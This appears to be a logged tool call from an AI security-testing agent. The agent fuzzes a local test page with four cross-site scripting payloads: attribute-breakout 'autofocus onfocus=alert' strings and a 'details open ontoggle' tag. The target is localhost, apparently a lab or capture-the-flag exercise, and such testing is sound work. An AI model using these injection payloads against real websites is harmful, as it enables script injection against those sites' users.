# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"测试属性注入与 details ontoggle 类载荷","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":4,"fuzztag":true,"max-body-size":1500,"max-requests":10,"query":{"name":"{{params(p)}}"},"timeout":15,"url":"http://127.0.0.1:32915/page","variables":{"p":["autofocus onfocus=alert(\"XSS\")","\" autofocus onfocus=alert(\"XSS\") x=\"","\u003cdetails open ontoggle=alert(\"XSS\")\u003e","autofocus onfocus=alert(\"XSS\") x=\"\u003c/form\u003e\u003cb\u003e"]}},"identifier":"test_attr_injection"}
```

